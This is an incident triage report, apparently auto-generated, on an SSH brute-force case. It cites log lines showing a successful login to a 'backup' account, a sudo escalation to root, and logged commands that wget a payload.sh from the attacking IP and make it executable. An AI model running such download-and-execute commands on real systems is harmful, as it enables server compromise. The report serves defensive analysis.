# وصف مختصر للحادثة

- Case: `my-incident-001`
- Incident class: `suspicious-login`
- Verdict: **lead**
- Severity: **high**
- Confidence: 0.55
- Analyzed: 2026-11-29T11:24:26Z

## Summary

Rule-based triage routed 27 event\(s\) to suspicious-login\. 27 event\(s\) meet a review-signal rule; this is not confirmation of compromise\. Sources: sshd, sudo\.

## Evidence-backed signals

- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:01 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54100 ssh2 Corroboration is required before confirming impact\. Evidence: `E-8df7bf958e3ce8e97e44`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:02 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54101 ssh2 Corroboration is required before confirming impact\. Evidence: `E-0f5b89e206b6ad8a8b02`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:03 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54102 ssh2 Corroboration is required before confirming impact\. Evidence: `E-4cd176b471c9158f8668`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:04 web-01 sshd\[3821\]: Failed password for admin from 198\.51\.100\.26 port 54103 ssh2 Corroboration is required before confirming impact\. Evidence: `E-07f457a8c5f206a8f35d`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:05 web-01 sshd\[3821\]: Invalid user pi from 198\.51\.100\.26 port 54104 Corroboration is required before confirming impact\. Evidence: `E-3cb5e0284cd710ac244c`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:06 web-01 sshd\[3821\]: Invalid user ubuntu from 198\.51\.100\.26 port 54105 Corroboration is required before confirming impact\. Evidence: `E-426431960a8afaab6a8b`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:07 web-01 sshd\[3821\]: Invalid user oracle from 198\.51\.100\.26 port 54106 Corroboration is required before confirming impact\. Evidence: `E-e5b9d82de4da746a0dd6`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:08 web-01 sshd\[3821\]: Failed password for postgres from 198\.51\.100\.26 port 54107 ssh2 Corroboration is required before confirming impact\. Evidence: `E-7d3ee82289594bda318f`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:09 web-01 sshd\[3821\]: Invalid user testuser from 198\.51\.100\.26 port 54108 Corroboration is required before confirming impact\. Evidence: `E-afe9167bab29f57be263`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:10 web-01 sshd\[3821\]: Invalid user deploy from 198\.51\.100\.26 port 54109 Corroboration is required before confirming impact\. Evidence: `E-98adb3e277c67ad9f6fa`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:11 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54110 ssh2 Corroboration is required before confirming impact\. Evidence: `E-91203114e053a634bc1a`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:12 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54111 ssh2 Corroboration is required before confirming impact\. Evidence: `E-8fe40bc4dadf65625a67`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:13 web-01 sshd\[3821\]: Invalid user git from 198\.51\.100\.26 port 54112 Corroboration is required before confirming impact\. Evidence: `E-3239d4fbff554933b55d`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:14 web-01 sshd\[3821\]: Invalid user ftp from 198\.51\.100\.26 port 54113 Corroboration is required before confirming impact\. Evidence: `E-7b3d6bf2d23fbc22cddc`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:15 web-01 sshd\[3821\]: Failed password for admin from 198\.51\.100\.26 port 54114 ssh2 Corroboration is required before confirming impact\. Evidence: `E-bcfef76391b08f264a86`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:00:16 web-01 sshd\[3821\]: Failed password for root from 198\.51\.100\.26 port 54115 ssh2 Corroboration is required before confirming impact\. Evidence: `E-a9958d497027771770aa`.
- **high — authentication challenge:** Telemetry record reports: Mar 15 02:00:17 web-01 sshd\[3821\]: error: maximum authentication attempts exceeded for root from 198\.51\.100\.26 port 54116 ssh2 Corroboration is required before confirming impact\. Evidence: `E-9ca06c1fbf959912f984`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:00 web-01 sshd\[3822\]: Failed password for root from 198\.51\.100\.12 port 61000 ssh2 Corroboration is required before confirming impact\. Evidence: `E-328fa20a90a79c709b5d`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:01 web-01 sshd\[3822\]: Failed password for root from 198\.51\.100\.12 port 61001 ssh2 Corroboration is required before confirming impact\. Evidence: `E-0be58a668365161efa82`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:02 web-01 sshd\[3822\]: Failed password for admin from 198\.51\.100\.12 port 61002 ssh2 Corroboration is required before confirming impact\. Evidence: `E-50ec774e80f3c0c5cc26`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:03 web-01 sshd\[3822\]: Invalid user ansible from 198\.51\.100\.12 port 61003 Corroboration is required before confirming impact\. Evidence: `E-55f6326a3b8eecabf162`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:04 web-01 sshd\[3822\]: Invalid user vagrant from 198\.51\.100\.12 port 61004 Corroboration is required before confirming impact\. Evidence: `E-a5da907815dacd8d37a5`.
- **medium — failed logon:** Telemetry record reports: Mar 15 02:10:05 web-01 sshd\[3822\]: Failed password for root from 198\.51\.100\.12 port 61005 ssh2 Corroboration is required before confirming impact\. Evidence: `E-fe6e71f61413e964db90`.
- **medium — signin:** Telemetry record reports: Mar 15 02:15:00 web-01 sshd\[4001\]: Accepted password for backup from 198\.51\.100\.12 port 61100 ssh2 Corroboration is required before confirming impact\. Evidence: `E-a1747b4557682d4922f0`.
- **high — elevation:** Telemetry record reports: Mar 15 02:15:05 web-01 sudo\[4010\]: backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/bin/bash Corroboration is required before confirming impact\. Evidence: `E-3850bac5d6586eb43d48`.
- **high — elevation:** Telemetry record reports: Mar 15 02:15:07 web-01 sudo\[4011\]: backup : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://198\.51\.100\.12/payload\.sh Corroboration is required before confirming impact\. Evidence: `E-5e763e1960b358d7382b`.
- **high — elevation:** Telemetry record reports: Mar 15 02:15:10 web-01 sudo\[4012\]: backup : TTY=pts/1 ; PWD=/root ; USER=root ; COMMAND=/bin/chmod 755 /tmp/payload\.sh Corroboration is required before confirming impact\. Evidence: `E-55006a4aa3e3d69a7eec`.

## Recommended analyst review

- Review the cited raw evidence, verify source coverage, and correlate independent identity, endpoint, network, or cloud telemetry before changing verdict\.

## Telemetry gaps

- Independent endpoint or device-attestation telemetry is absent; device compliance is unverified\.
- Identity session and token telemetry is absent; session continuity and revocation are unverified\.
- Source coverage and export completeness were not independently verified; a partial export cannot establish a clean result\.
- No response action was executed; analyst authorization and service-owner coordination are required for containment\.
